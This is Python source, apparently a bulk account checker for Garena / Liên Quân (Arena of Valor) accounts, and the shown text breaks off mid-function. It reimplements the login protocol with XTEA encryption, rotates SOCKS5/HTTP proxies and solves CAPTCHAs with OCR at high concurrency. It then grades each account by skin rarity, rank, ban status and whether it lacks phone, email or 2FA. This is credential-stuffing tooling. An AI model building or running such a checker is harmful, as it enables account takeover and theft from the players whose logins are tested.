import os
import re
import sys
import time
import json
import uuid
import base64
import random
import socket
import struct
import hashlib
import datetime as _dt
import threading
import unicodedata
from io import BytesIO
from concurrent.futures import ThreadPoolExecutor

import requests as _requests
_requests.packages.urllib3.disable_warnings()

try:
    from flask import Flask, request, jsonify, Response
except ImportError:
    raise RuntimeError("Thiếu Flask. Cài đặt bằng lệnh: pip install flask requests")

# Optional dependencies for CAPTCHA OCR (nếu có)
try:
    import cv2
    import numpy as _np
except ImportError:
    cv2 = None
    _np = None

try:
    from PIL import Image, ImageFilter
except ImportError:
    Image = None
    ImageFilter = None

try:
    import ddddocr
except ImportError:
    ddddocr = None


# ── Server & Protocol Constants ──────────────────────────────────────────────
HOST = "mconnect.gxx.garenanow.com"
PORT = 19000
_HOST_IP = None
_HOST_IP_lock = threading.Lock()

CLIENT_PLATFORM_ANDROID = 17
CLIENT_VERSION = 283
CLIENT_TYPE = 4352
CMD_LOGIN_PREPARE = 256
CMD_LOGIN = 257
CMD_LOGIN_INFO_GET = 276
CMD_SESSION_TOKEN_GET = 278
CMD_USER_BASIC_INFO_LIST_GET = 289
CMD_USER_ACCOUNT_INFO_GET = 342
CMD_SSO_KEY_GET = 442
CMD_APP_OAUTH_LOGIN = 439
CMD_FB_USER_INFO_GET = 467
CMD_C2S_REQUEST = 2

LIEN_QUAN_APP_ID = 100054
ROV_TH_APP_ID = 100055
FC_MOBILE_VN_APP_ID = 100155
DF_GARENA_CLIENT_ID = 100151
PACKET_VERSION = (CLIENT_PLATFORM_ANDROID << 24) + CLIENT_VERSION
CLIENT_ID_MASK = 4354
_pkt_counter = random.randint(0, 0x3FFFFF)

_MAX_CONN = 100
_conn_sem = threading.Semaphore(_MAX_CONN)
_HTTP_POOL = None
_HTTP_POOL_LOCK = threading.Lock()
_proxy_type_cache = {}
_proxy_type_lock = threading.Lock()


def _next_id() -> int:
    global _pkt_counter
    _pkt_counter = (_pkt_counter + 1) & 0x7FFFFFFF
    return CLIENT_ID_MASK | _pkt_counter


def _ensure_http_pool():
    global _HTTP_POOL
    if _HTTP_POOL is None:
        with _HTTP_POOL_LOCK:
            if _HTTP_POOL is None:
                _HTTP_POOL = ThreadPoolExecutor(max_workers=256, thread_name_prefix="web_http")
    return _HTTP_POOL


def _resolve_host_ip(timeout: int = 5) -> str:
    global _HOST_IP
    if _HOST_IP:
        return _HOST_IP
    with _HOST_IP_lock:
        if _HOST_IP:
            return _HOST_IP
        candidates = []
        try:
            for info in socket.getaddrinfo(HOST, PORT, socket.AF_INET, socket.SOCK_STREAM):
                ip = info[4][0]
                if ip not in candidates:
                    candidates.append(ip)
        except Exception:
            pass
        for i in range(14, 25):
            ip = f"103.247.205.{i}"
            if ip not in candidates:
                candidates.append(ip)
        for ip in candidates:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                s.connect((ip, PORT))
                s.close()
                _HOST_IP = ip
                return ip
            except Exception:
                continue
        try:
            _HOST_IP = socket.gethostbyname(HOST)
        except Exception:
            _HOST_IP = HOST
        return _HOST_IP


def _make_fast_socket(timeout: int = 15):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock.settimeout(timeout)
    return sock


def parse_proxy_line(line: str):
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    parts = line.split(":")
    if len(parts) >= 4:
        return (parts[0].strip(), int(parts[1].strip()), parts[2].strip(), parts[3].strip())
    if len(parts) >= 2:
        return (parts[0].strip(), int(parts[1].strip()), None, None)
    return None


def _get_http_proxies(proxy):
    if not proxy:
        return None
    ip, port, user, pw = proxy
    ptype = _proxy_type_cache.get((ip, port), "socks5")
    auth = f"{user}:{pw}@" if (user and pw) else ""
    scheme = "socks5" if ptype == "socks5" else "http"
    url = f"{scheme}://{auth}{ip}:{port}"
    return {"http": url, "https": url}


def _connect_via_socks5(sock, dest_host: str, dest_port: int, user=None, pw=None):
    sock.sendall(b"\x05\x02\x00\x02" if (user and pw) else b"\x05\x01\x00")
    resp = b""
    while len(resp) < 2:
        chunk = sock.recv(2)
        if not chunk:
            raise ConnectionError("SOCKS5 closed during greeting")
        resp += chunk
    if resp[0] != 5 or resp[1] == 0xFF:
        raise ConnectionError("SOCKS5 auth method rejected")
    if resp[1] == 2:
        u = (user or "").encode("utf-8")
        p = (pw or "").encode("utf-8")
        sock.sendall(bytes([1, len(u)]) + u + bytes([len(p)]) + p)
        auth_resp = b""
        while len(auth_resp) < 2:
            chunk = sock.recv(2)
            if not chunk:
                raise ConnectionError("SOCKS5 closed during auth")
            auth_resp += chunk
        if auth_resp[1] != 0:
            raise ConnectionError("SOCKS5 auth failed")
    host_enc = dest_host.encode("utf-8")
    req = b"\x05\x01\x00\x03" + bytes([len(host_enc)]) + host_enc + struct.pack(">H", dest_port)
    sock.sendall(req)
    conn_resp = b""
    while len(conn_resp) < 10:
        chunk = sock.recv(10)
        if not chunk:
            raise ConnectionError("SOCKS5 closed during connect")
        conn_resp += chunk
    if conn_resp[0] != 5 or conn_resp[1] != 0:
        raise ConnectionError(f"SOCKS5 connect failed: code={conn_resp[1]}")


def _connect_via_proxy(proxy, dest_host: str, dest_port: int, timeout: int = 15):
    ip, port, user, pw = proxy
    key = (ip, port)
    cached = _proxy_type_cache.get(key)

    def _try_socks5():
        s = _make_fast_socket(timeout)
        s.connect((ip, port))
        _connect_via_socks5(s, dest_host, dest_port, user, pw)
        return s

    def _try_http():
        s = _make_fast_socket(timeout)
        s.connect((ip, port))
        line = f"CONNECT {dest_host}:{dest_port} HTTP/1.1\r\nHost: {dest_host}:{dest_port}\r\n"
        if user and pw:
            cred = base64.b64encode(f"{user}:{pw}".encode()).decode()
            line += f"Proxy-Authorization: Basic {cred}\r\n"
        line += "\r\n"
        s.sendall(line.encode())
        resp = b""
        while b"\r\n\r\n" not in resp:
            chunk = s.recv(4096)
            if not chunk:
                raise ConnectionError("Proxy closed CONNECT")
            resp += chunk
        if "200" not in resp.split(b"\r\n")[0].decode(errors="replace"):
            s.close()
            raise ConnectionError("Proxy CONNECT rejected")
        return s

    if cached == "socks5":
        return _try_socks5()
    if cached == "http":
        return _try_http()
    try:
        s = _try_socks5()
        with _proxy_type_lock:
            _proxy_type_cache[key] = "socks5"
        return s
    except Exception:
        s = _try_http()
        with _proxy_type_lock:
            _proxy_type_cache[key] = "http"
        return s


# ── XTEA-CBC & Protobuf ──────────────────────────────────────────────────────
_XTEA_DELTA = 0x9E3779B9
_XTEA_ROUNDS = 32


def _mix(v: int) -> int:
    return ((v << 4) & 0xFFFFFFFF) ^ (v >> 5)


def _xtea_enc_block(v0: int, v1: int, key: bytes):
    k = struct.unpack("<4I", key)
    s = 0
    for _ in range(_XTEA_ROUNDS):
        v0 = (v0 + (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s = (s + _XTEA_DELTA) & 0xFFFFFFFF
        v1 = (v1 + (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1


def _xtea_dec_block(v0: int, v1: int, key: bytes):
    k = struct.unpack("<4I", key)
    s = (_XTEA_DELTA * _XTEA_ROUNDS) & 0xFFFFFFFF
    for _ in range(_XTEA_ROUNDS):
        v1 = (v1 - (((_mix(v0) + v0) & 0xFFFFFFFF) ^ ((s + k[(s >> 11) & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
        s = (s - _XTEA_DELTA) & 0xFFFFFFFF
        v0 = (v0 - (((_mix(v1) + v1) & 0xFFFFFFFF) ^ ((s + k[s & 3]) & 0xFFFFFFFF))) & 0xFFFFFFFF
    return v0, v1


def xtea_encrypt(data: bytes, key: bytes) -> bytes:
    pad = 8 - len(data) % 8
    data = data + bytes([pad] * pad)
    R = struct.unpack("<Q", os.urandom(8))[0]
    enc_R = struct.pack("<2I", *_xtea_enc_block(*struct.unpack("<2I", struct.pack("<Q", R)), key))
    prev = enc_R
    out = bytearray(enc_R)
    pt_sum = R
    last_ct = enc_R
    for i in range(0, len(data), 8):
        pt_block = data[i:i + 8]
        pt_sum = (pt_sum + struct.unpack("<Q", pt_block)[0]) & 0xFFFFFFFFFFFFFFFF
        blk = bytes(a ^ b for a, b in zip(pt_block, prev))
        v0, v1 = _xtea_enc_block(*struct.unpack("<2I", blk), key)
        prev = struct.pack("<2I", v0, v1)
        last_ct = prev
        out.extend(prev)
    check_input = struct.unpack("<Q", last_ct)[0] ^ pt_sum
    out.extend(struct.pack("<2I", *_xtea_enc_block(*struct.unpack("<2I", struct.pack("<Q", check_input)), key)))
    return bytes(out)


def xtea_decrypt(data: bytes, key: bytes) -> bytes:
    if len(data) < 24 or len(data) % 8 != 0:
        return data
    iv = data[:8]
    body = data[8:-8]
    out = bytearray()
    prev = iv
    for i in range(0, len(body), 8):
        blk = body[i:i + 8]
        v0, v1 = _xtea_dec_block(*struct.unpack("<2I", blk), key)
        out.extend(bytes(a ^ b for a, b in zip(struct.pack("<2I", v0, v1), prev)))
        prev = blk
    if out:
        pad = out[-1]
        if 1 <= pad <= 8 and all(b == pad for b in out[-pad:]):
            out = out[:-pad]
    return bytes(out)


def _varint_enc(n: int) -> bytes:
    out = bytearray()
    while n > 0x7F:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n & 0x7F)
    return bytes(out)


def _pf_varint(tag: int, n: int) -> bytes:
    return _varint_enc((tag << 3) | 0) + _varint_enc(n)


def _pf_bytes(tag: int, b: bytes) -> bytes:
    return _varint_enc((tag << 3) | 2) + _varint_enc(len(b)) + b


def _pf_str(tag: int, s: str) -> bytes:
    return _pf_bytes(tag, s.encode("utf-8"))


def _proto_decode(data: bytes) -> dict:
    fields = {}
    pos = 0
    while pos < len(data):
        try:
            key = 0
            shift = 0
            while True:
                b = data[pos]
                pos += 1
                key |= (b & 0x7F) << shift
                if not (b & 0x80):
                    break
                shift += 7
            fn, wt = key >> 3, key & 7
            if wt == 0:
                val = 0
                shift = 0
                while True:
                    b = data[pos]
                    pos += 1
                    val |= (b & 0x7F) << shift
                    if not (b & 0x80):
                        break
                    shift += 7
                fields[fn] = val
            elif wt == 2:
                ln = 0
                shift = 0
                while True:
                    b = data[pos]
                    pos += 1
                    ln |= (b & 0x7F) << shift
                    if not (b & 0x80):
                        break
                    shift += 7
                fields[fn] = data[pos:pos + ln]
                pos += ln
            else:
                break
        except IndexError:
            break
    return fields


def _build_frame(cmd: int, body: bytes) -> bytes:
    hdr = (
        _pf_varint(1, PACKET_VERSION) +
        _pf_varint(2, _next_id()) +
        _pf_varint(3, CMD_C2S_REQUEST) +
        _pf_varint(4, cmd) +
        _pf_varint(6, int(time.time()))
    )
    payload = struct.pack(">H", len(hdr)) + hdr + body
    return struct.pack("<I", len(payload)) + payload


def _recvall(sock, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("Connection dropped")
        buf += chunk
    return buf


def _recv_frame(sock) -> tuple:
    size = struct.unpack("<I", _recvall(sock, 4))[0]
    payload = _recvall(sock, size)
    hdr_len = struct.unpack(">H", payload[:2])[0]
    hdr = _proto_decode(payload[2:2 + hdr_len])
    body = payload[2 + hdr_len:]
    return hdr, body


def _recv_cmd_frame(sock, target_cmd: int, max_tries: int = 5) -> tuple:
    last_hdr, last_body = {5: -1}, b""
    for _ in range(max_tries):
        hdr, body = _recv_frame(sock)
        last_hdr, last_body = hdr, body
        if hdr.get(4, 0) == target_cmd:
            return hdr, body
    return last_hdr, last_body


def _account_type(account: str) -> int:
    if account.isdigit():
        return 3
    if "@" in account:
        return 2
    try:
        int(account)
        return 0
    except ValueError:
        return 1


def _build_login_prepare(account: str, rand_key: bytes, captcha_key: str = "", captcha: str = "") -> bytes:
    inner = (
        _pf_varint(1, 0) +
        _pf_varint(2, _account_type(account)) +
        _pf_str(3, account) +
        _pf_varint(4, CLIENT_TYPE) +
        _pf_varint(5, CLIENT_VERSION)
    )
    if captcha_key:
        inner += _pf_str(7, captcha_key)
    if captcha:
        inner += _pf_str(8, captcha)
    return _pf_bytes(1, rand_key) + _pf_bytes(2, xtea_encrypt(inner, rand_key))


def _derive_login_key(password: str, salt: str, verify_code: str):
    md5hex = hashlib.md5(password.encode("utf-8")).hexdigest()
    inner_hex = hashlib.sha256((md5hex + salt).encode("utf-8")).digest().hex()
    xtea_key = hashlib.sha256((inner_hex + verify_code).encode("utf-8")).digest()[:16]
    return xtea_key, md5hex.encode("ascii")


def _build_login(password: str, salt: str, verify_code: str):
    xtea_key, pw_hash = _derive_login_key(password, salt, verify_code)
    user_status_bytes = _pf_varint(2, 4608)
    device_id = os.urandom(16)
    inner = (
        _pf_bytes(1, pw_hash) +
        _pf_varint(2, 0) +
        _pf_bytes(3, user_status_bytes) +
        _pf_bytes(4, device_id)
    )
    return _pf_bytes(1, xtea_encrypt(inner, xtea_key)), xtea_key


def _build_enc_frame(cmd: int, body: bytes, session_key: bytes) -> bytes:
    hdr = (
        _pf_varint(1, PACKET_VERSION) +
        _pf_varint(2, _next_id()) +
        _pf_varint(3, CMD_C2S_REQUEST) +
        _pf_varint(4, cmd) +
        _pf_varint(6, int(time.time()))
    )
    payload = struct.pack(">H", len(hdr)) + hdr + body
    enc_payload = xtea_encrypt(payload, session_key)
    return struct.pack("<I", len(enc_payload)) + enc_payload


def _recv_enc_frame(sock, session_key: bytes) -> tuple:
    size = struct.unpack("<I", _recvall(sock, 4))[0]
    payload = xtea_decrypt(_recvall(sock, size), session_key)
    hdr_len = struct.unpack(">H", payload[:2])[0]
    return _proto_decode(payload[2:2 + hdr_len]), payload[2 + hdr_len:]


def _send_cmd(sock, cmd: int, body: bytes, session_key: bytes, max_tries: int = 5) -> tuple:
    sock.sendall(_build_enc_frame(cmd, body, session_key))
    for _ in range(max_tries):
        hdr, resp_body = _recv_enc_frame(sock, session_key)
        if hdr.get(4, 0) == cmd:
            return hdr, resp_body
    return {5: -1}, b""


# ── Skin Classification ──────────────────────────────────────────────────────
SKIN_SSS = {
    "10620": "Krixi Phù thủy thời không", "11101": "Violet Thứ nguyên vệ thần",
    "11107": "Violet Thứ nguyên vệ thần", "11119": "Violet Vọng nguyệt Long Cơ",
    "11607": "Butterfly Phượng Cửu Thiên", "12909": "Triệu Vân Minh Chung Long Đế",
    "12912": "Triệu Vân Minh Chung Long Đế", "13011": "Airi Bích hải thánh nữ",
    "13014": "Airi Thứ nguyên Vệ thần", "13015": "Airi Thứ nguyên Vệ thần",
    "13116": "Murad Tuyệt thế thần binh", "13118": "Murad Thánh Luân Kiếm Thánh",
    "13207": "Hayate Tu Di Thánh Đế", "13210": "Hayate Tu Di Thánh Đế",
    "13314": "Valhein Thứ nguyên vệ thần", "13613": "Ilumia Lưỡng Nghi Long Hậu",
    "14111": "Lauriel Thứ nguyên vệ thần", "14114": "Lauriel Thứ nguyên vệ thần",
    "15009": "Nakroth thứ nguyên vệ thần", "15010": "Nakroth thứ nguyên vệ thần",
    "15013": "Nakroth Quỷ thương liệp đế", "15015": "Nakroth Bạch diện chiến thương",
    "15217": "Điêu Thuyền Nhật Nguyệt Thánh Linh", "15412": "Yena Huyền cửu thiên",
    "15710": "Raz Bão vũ Cuồng lôi", "19007": "Tulen Chí tôn kiếm tiên",
    "19009": "Tulen Thần sứ ST.L-79", "19607": "Yena Huyền cửu thiên",
    "19613": "Yena Thần Sứ kiều diễm", "19908": "Eland'orr Mộng Giới Thần Chủ",
    "50105": "Tel'Annas Thần sứ F.E.E-X1", "50108": "Tel'Annas Thứ nguyên vệ thần",
    "50112": "Tel'Annas Tân niên vệ thần", "50119": "Tel'Annas Lân Quang Thánh Diệu",
    "51012": "Liliana Ma Pháp Tối Thượng", "51015": "Liliana Ma Pháp Tối Thượng",
    "51810": "Quillen Nghịch thiên long đế", "52011": "Veres Lưu ly Long mẫu",
    "52414": "Capheny Càn Nguyên Điện Chủ", "54307": "Aya Công chúa cầu vồng",
    "54804": "Bijan Kình thiên Long Kỵ",
}

SKIN_SS = {
    "10603": "Krixi Tiệc Bãi Biển", "10704": "Zephys Siêu việt", "10705": "Zephys Siêu việt",
    "10711": "Zephys Kỷ Nguyên Hổ Phách", "10714": "Zephys Kỷ Nguyên Hổ Phách",
    "10801": "Gildur Tiệc Bãi Biển", "10912": "Veera A.I Love you",
    "10915": "Veera Thất Sát - Thượng Sinh", "10916": "Veera My Melody's Love",
    "11105": "Violet Tiệc bãi biển", "11109": "Violet Vợ người ta", "11110": "Violet Vợ người ta",
    "11112": "Violet Thần long tỷ tỷ", "11113": "Violet Huyết Ma Thần", "11115": "Violet Thần long tỷ tỷ",
    "11202": "Yorn Thế Tử Nguyệt Tộc", "11204": "Yorn Long thần soái", "11205": "Yorn Long thần soái",
    "11212": "Yorn Vệ Binh ngân hà", "11215": "Yorn Conan Edogawa",
    "11604": "Butterfly Nữ Quái Nổi Loạn", "11610": "Butterfly Asuna Tia chớp",
    "11614": "Butterfly Kim ngư thần nữ", "11616": "Butterfly Thánh nữ khởi nguyên",
    "11619": "Butterfly Rockgirl Siêu Đẳng", "11808": "Alice Quân Nhạc Athanor",
    "12008": "Mina Linh Xà yêu vũ", "12304": "Maloch Đại Tướng Robot",
    "12606": "Arduin Bạch vệ chiến giáp", "12608": "Arduin Ngạo Hổ Hàn Đao",
    "12801": "Lữ Bố Tiệc Bãi Biển", "12806": "Lữ Bố Tư lệnh Robot", "12812": "Lữ Bố Cửu Thiên Lôi Thần",
    "12907": "Triệu Vân Kỵ sĩ tận thế", "12913": "Triệu Vân Chiến Thần Vô Song",
    "13005": "Airi Kiemono", "13006": "Airi Bạch Kiemono",
    "13104": "Murad Siêu việt", "13108": "Murad Siêu việt 2.0", "13109": "Murad Chí tôn thần kiếm",
    "13204": "Hayate Tử thần vũ trụ", "13212": "Hayate Thống Soái Dạ Ưng",
    "13302": "Valhein Vũ khí tối thượng", "13313": "Valhein Đệ nhất thần thám", "13316": "Valhein Mã Hành Vạn Lý",
    "13609": "Ilumia Khải Huyền Thiên Hậu", "13612": "Ilumia Nộ hải Thiên ngư",
    "13705": "Paine Tử xà Bá tước", "14104": "Lauriel Thánh quang sứ", "14107": "Lauriel Tinh vân sứ",
    "14109": "Lauriel thiên sứ công nghệ", "14110": "Lauriel Phi thiên", "14117": "Lauriel Vũ khúc miêu ảnh",
    "14118": "Lauriel Thiên nữ Dạ Ưng", "14120": "Lauriel Mã Đằng Cửu Thế",
    "14206": "Natalya Nghiệp Hoả Yêu Hậu", "14213": "Natalya Nguyệt Ảnh Kiếm Tiên", "14214": "Natalya Kuromi's Heart",
    "14404": "Taara Tiệc bãi biển", "15007": "Nakroth Lôi Quang Sứ",
    "15202": "Điêu Thuyền Tiệc bãi biển", "15204": "Điêu Thuyền WaVe",
    "15211": "Điêu Thuyền Thất Tịch Tiên Tử", "15216": "Điêu Thuyền Tuế Hàn Đỗ Quyên",
    "15409": "Yena WaVe", "15413": "Yena Trấn Yêu Thần Lộc", "15611": "Aleister HLV bất bại",
    "15704": "Raz Chiến thần Muay Thái", "15705": "Raz Siêu việt",
    "15903": "Dolia Nhật Ký Tình Yêu", "15905": "Dolia Mã Khởi Thiên Ca",
    "16304": "Ryoma Samurai huyền thoại", "16311": "Ryoma Maple Frost",
    "16607": "Arthur Siêu Việt", "16612": "Arthur Pompompurin Oath",
    "16703": "Ngộ Không Siêu việt", "16705": "Ngộ Không Siêu việt 2.0",
    "16710": "Ngộ Không Tân niên Võ Thần", "16711": "Ngộ Không Thần Giáp Xích Diễm", "16712": "Ngộ Không Tề Thiên Võ Thánh",
    "17106": "Cresht Bách Tướng Lão Tam", "17309": "Fennik Phong Tranh Thám Xuân",
    "17408": "Stuart Siêu Trùm phản diện", "18408": "Helen Bé Hoa Xuân",
    "18702": "Arum Vũ khúc long hổ", "18704": "Arum Vũ khúc thần sứ",
    "19002": "Tulen Tân Thần Thiên Hà", "19006": "Tulen Tân thần hoàng kim",
    "19012": "Tulen Tân niên vệ thần", "19013": "Tulen Tiêu Dao Vũ Thần", "19016": "Tulen Thiên Cơ Bạch Trạch",
    "19109": "Rouie Lữ hành Thời không", "19509": "Enzo Sát thần Bạch Hổ",
    "19605": "Elsu Sứ giả tận thế", "19609": "Elsu Trấn thiên phi hồ",
    "20601": "Charlotte Hexsword",
    "50111": "Tel'Annas Vũ khúc yêu hồ", "50117": "Tel'Annas Thiên Vũ Thần Long",
    "50120": "Tel'annas Kỷ Nguyên Hổ Phách", "50121": "Tel'annas Tiệc bãi biển",
    "50604": "Omen Đao phủ tận thế", "51003": "Liliana Nguyệt mị ly", "51004": "Liliana Tiểu thơ anh đào",
    "51005": "Liliana Tân nguyệt mị ly", "51009": "Liliana WaVe", "51013": "Liliana Lưu Thủy Thần Long",
    "51208": "Rourke Bách Tướng Lão Đại", "51306": "Zata Chí tôn Tà Phượng",
    "51504": "Richter Kiếm thần Susanoo", "51808": "Quillen Nghịch thiên long đế", "51814": "Quillen Thẩm phán Trăng khuyết",
    "52007": "Veres Kimono", "52014": "Veres Idol Giáng Sinh",
    "52108": "Florentino Bá vương Âm nhạc", "52113": "Florentino Kỷ Nguyên Hổ Phách",
    "52404": "Capheny Kimono", "52709": "Sephera Bách nhạn ngân linh", "52710": "Sephera Nova Stardust",
    "52908": "Volkath Ma Ảnh Thần Đao", "53304": "Laville Xạ Thần Tinh Vệ",
    "53309": "Laville Vệ binh giáng sinh", "53311": "Laville Thợ Săn Truy Ảnh",
    "53503": "Sinestrea Wave", "53513": "Sinestrea Định Vị Tuyệt Đối",
    "53611": "Aoi Bách thú triều Long", "53612": "Aoi Mikasa",
    "53701": "Allain Hắc kiếm sĩ Kirito", "53703": "Allain Tuyết sơn song kiếm",
    "54507": "Yue Hỗn Độn Thần Ma", "54607": "Teeri Vân Y Cẩm Tú",
    "54802": "Bijan Hoàng kim cơ giáp", "54805": "Bijan Lữ Hành Thời Không", "54806": "Bijan Giai điệu Giáng Sinh",
    "56301": "Heino Nhật Ký Tình Yêu", "56703": "Erin Tình yêu cổ tích", "56704": "Erin Huyễn Ảnh Mị Điệp",
    "59802": "Bolt Baron Thiên Phủ", "59901": "Billow Thiên Tướng - Độ Ách", "59902": "Billow T-Rex Bất Bại",
}

SKIN_ANIME = {
    "10611": "Krixi Anime", "10709": "Zephys Inosuke Hashibira", "10914": "Veera Phù thủy Hội họa",
    "11120": "Violet Nobara Kugisaki", "11213": "Yorn Conan Edogawa", "11215": "Yorn Conan Edogawa",
    "11610": "Butterfly Asuna Tia chớp", "11611": "Butterfly Stacia",
    "11810": "Alice Phi hành gia", "11812": "Alice - Eternal Sailor Chibi Moon",
    "12808": "Lữ Bố Ichigo Kurosaki", "13111": "Murad Byakuya Kuchiki", "13112": "Murad Zenitsu Agatsuma",
    "13213": "Hayate Siêu đạo chích Kid", "13706": "Paine Megumi Fushiguro",
    "14412": "Taara Shion", "15012": "Nakroth Killua", "15016": "Nakroth Levi",
    "15212": "Eternal Sailor Moon", "15304": "Kaine Chiến Binh Kim Quang",
    "15707": "Raz Saitama Cosplay", "15711": "Raz Gon", "16307": "Ryoma Ultraman",
    "16310": "Ryoma Ailing Samurai", "16311": "Ryoma Maple Frost", "16707": "Ngộ Không Nhóc tỳ bá đạo",
    "16909": "Slimz Siêu Cấp Tối Thượng", "17108": "Cresht Eren Jaegar", "17405": "Stuart Đạo tặc tử quang",
    "17706": "Lindis Đồng phục Shihakusho", "19015": "Tulen Satoru Gojo", "19506": "Enzo Sát quỷ đoàn",
    "19508": "Enzo Kurapika", "19906": "Eland'orr-Tuxedo", "50118": "Tel'Annas Jujutsu Sorcerer",
    "51305": "Zata Tác gia đương đại", "51907": "Annette Nữ sinh trung học",
    "52008": "Veres Phù thủy trang điểm", "52105": "Florentino SEVEN", "52110": "Florentino Hisoka",
    "52204": "Errol Genos", "52407": "Capheny Harley Quinn", "52415": "Capheny Bugcag Assemble",
    "52809": "Qi Milim Nava", "52810": "Qi Annie Leonhart", "53107": "Keera Nezuko Kamado",
    "53308": "Laville Chiến thần MOBA", "53702": "Allain Kirito", "53806": "Iggy Rimuru Tempest",
    "54002": "Bright Toshiro Hitsugaya", "54309": "Aya Cinnamoroll's Dream", "54402": "Yan Tanjiro Kamado",
    "59702": "Biron Yuji Itadori",
}


def _classify_skins(owned_ids: list) -> dict:
    ss_list, sss_list, anime_list = [], [], []
    prefixes = set()
    for item_id in owned_ids:
        sid = str(item_id)
        if sid in SKIN_SSS:
            sss_list.append(SKIN_SSS[sid])
        if sid in SKIN_SS:
            ss_list.append(SKIN_SS[sid])
        if sid in SKIN_ANIME:
            anime_list.append(SKIN_ANIME[sid])
        prefixes.add(sid[:3])
    return {
        "total_skins": len(owned_ids),
        "total_champs": len(prefixes),
        "ss": len(ss_list),
        "ss_list": ss_list,
        "sss": len(sss_list),
        "sss_list": sss_list,
        "anime": len(anime_list),
        "anime_list": anime_list,
    }


def _translate_aov_rank(rank_str: str) -> str:
    if not rank_str:
        return ""
    s = rank_str.lower()
    if any(k in s for k in ("บรอนซ์", "bronze", "青銅")):
        return "Đồng"
    if any(k in s for k in ("ซิลเวอร์", "silver", "白銀")):
        return "Bạc"
    if any(k in s for k in ("โกลด์", "gold", "黃金")):
        return "Vàng"
    if any(k in s for k in ("แพลทินัม", "platinum", "鉑金")):
        return "Bạch Kim"
    if any(k in s for k in ("ไดมอนด์", "diamond", "鑽石")):
        return "Kim Cương"
    if any(k in s for k in ("คอมมานเดอร์", "commander", "星耀")):
        return "Tinh Anh"
    if any(k in s for k in ("กลอเรียสรูเลอร์", "glorious ruler")):
        return "Thách Đấu"
    if any(k in s for k in ("ซูพรีมคอนเควอร์เรอร์", "supreme conqueror", "璀璨傳說")):
        return "Chiến Tướng"
    if any(k in s for k in ("คอนเควอร์เรอร์", "conqueror", "master", "戰場傳說")):
        return "Cao Thủ"
    return rank_str


def _is_yes(value) -> bool:
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return value != 0
    if isinstance(value, str):
        return value.strip().upper() in {"YES", "Y", "TRUE", "1", "ON", "BAN", "BANNED"}
    return False


def _is_banned_info(ban_info) -> bool:
    if not ban_info:
        return False
    if _is_yes(ban_info):
        return True
    if isinstance(ban_info, dict):
        for k in ("isBan", "isBanned", "banned", "ban", "active"):
            if k in ban_info and _is_yes(ban_info.get(k)):
                return True
        now_ts = int(time.time())
        for k in ("endTime", "banEndTime", "expireAt", "expiredAt", "unbanTime"):
            try:
                t = int(float(ban_info.get(k) or 0))
                if t > 10_000_000_000:
                    t //= 1000
                if t > now_ts:
                    return True
            except Exception:
                pass
    if isinstance(ban_info, (list, tuple, set)):
        return any(_is_banned_info(x) for x in ban_info)
    return False


def _normalize_country(code: str) -> str:
    if not code:
        return "UNKNOWN"
    c = str(code).strip().upper()
    mapping = {
        "VN": "VIET NAM", "84": "VIETNAM", "TH": "THAILAND", "66": "THAILAND",
        "TW": "TAIWAN", "886": "TAIWAN", "ID": "INDONESIA", "62": "INDONESIA",
        "SG": "SINGAPORE", "65": "SINGAPORE", "MY": "MALAYSIA", "60": "MALAYSIA",
        "PH": "PHILIPPINES", "63": "PHILIPPINES",
    }
    return mapping.get(c, c)


def _derive_tinh_trang(h: dict) -> str:
    pw = bool(h.get("password_set", False))
    email_v = int(h.get("email_v", 0) or 0)
    masked_email = (h.get("masked_email") or "").strip()
    has_email = bool(h.get("email_verified")) or email_v > 0 or bool(
        masked_email and masked_email.replace("*", "").replace("@", "").replace(".", "")
    )
    prefill_phone = (h.get("aov_prefill_mobile") or "").strip() or (h.get("fcmobile_prefill_mobile") or "").strip()
    has_phone = bool(h.get("mobile_bound")) or bool((h.get("masked_phone") or "").strip()) or bool(prefill_phone)
    fb = bool(h.get("fb_linked", False))
    cccd = bool((h.get("idcard") or "").replace("*", ""))
    auth = bool(h.get("authenticator_enable", 0) or h.get("two_step_verify", 0))

    parts = []
    if has_phone:
        parts.append("SĐT")
    if has_email:
        parts.append("Mail")
    if fb:
        parts.append("FB")
    if cccd:
        parts.append("CCCD")
    if auth:
        parts.append("2FA")
    if pw:
        parts.append("Pass")

    if not parts:
        base = "Acc Trắng"
    elif len(parts) >= 4:
        base = "Full Info"
    else:
        base = "Acc Dính " + " + ".join(parts)

    suffix = []
    if _is_yes(h.get("aov_banned", "")):
        suffix.append("BAN")
    if int(h.get("suspicious", 0) or 0):
        suffix.append("Suspicious")
    return base + (" [" + " + ".join(suffix) + "]" if suffix else "")


# ── TCP + HTTP Checkers ──────────────────────────────────────────────────────
def _fetch_login_info(sock, session_key: bytes) -> dict:
    try:
        hdr, body = _send_cmd(sock, CMD_LOGIN_INFO_GET, b"", session_key)
        if hdr.get(5, 0) != 0:
            return {}
        f = _proto_decode(body)
        info = {}
        if 14 in f:
            info["region"] = f[14].decode("utf-8", errors="ignore") if isinstance(f[14], bytes) else str(f[14])
        if 13 in f and isinstance(f[13], bytes):
            acc = _proto_decode(f[13])
            if 1 in acc:
                info["shells"] = acc[1]
            if 2 in acc:
                info["topup_time"] = acc[2]
        if 4 in f:
            info["created_time"] = f[4]
        if 5 in f:
            info["last_login"] = f[5]
        if 17 in f and isinstance(f[17], bytes):
            fbp = _proto_decode(f[17])
            if 1 in fbp:
                info["fb_uid_login"] = fbp[1].decode("utf-8", errors="ignore") if isinstance(fbp[1], bytes) else str(fbp[1])
            if 2 in fbp:
